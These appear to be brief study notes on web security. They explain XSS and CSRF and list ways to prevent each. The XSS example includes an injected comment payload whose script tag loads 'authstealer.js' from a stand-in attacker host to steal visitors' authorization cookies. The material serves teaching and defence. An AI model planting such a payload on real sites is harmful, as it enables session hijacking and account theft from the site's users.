### XSS(Cross Site Scripting)

**Description**

It's about injecting malicious scripts in web pages, so an attacker can cause a web site to render with unintended script content.

**How it works**

an attacker must first find a way to inject a payload into a web page that the victim visits.

**Example**
1. Hacker observes that your website contains an XSS vulnerability — the comments section will display whatever is typed for a new comment, even if the comment text contains HTML tags, so all script tags are executed
2. Hacker posts a new comment:
> I love the puppies in this story! They’re so cute!<script src="http://hackityhack.com/authstealer.js">
3. The `authstealer.js` script accesses the current user’s authorization cookie and sends it to a secret server for storage
4. Now, when anyone visits the webpage with Hacker’s comment, the authstealer.js script will run and steal the current user’s authorization cookie data
5. Hacker can now impersonate visitors with valid accounts on your website — e.g., Hacker could login as a user and steal the credit card information stored in the account profile of the impersonated user

**solution**
- escape untrusted input strings
- sanitize HTML input
- don’t store private information in session cookies — session data is public, for the most part

### CSRF (cross-site request forgery)
**What is CSRF**

At a high-level, the web browser is confused by an HTTP request that forges the identity of a legitimate user. A CSRF vulnerability causes the web application to process an **attacker-specified request** within the context of the victim's authenticated session. 

**how to avoid - user perspective**
- Logging off web applications when not in use
- Securing usernames and passwords
- Not allowing browsers to remember passwords
- Avoiding simultaneously browsing while logged into an application

**how to avoid - developer**
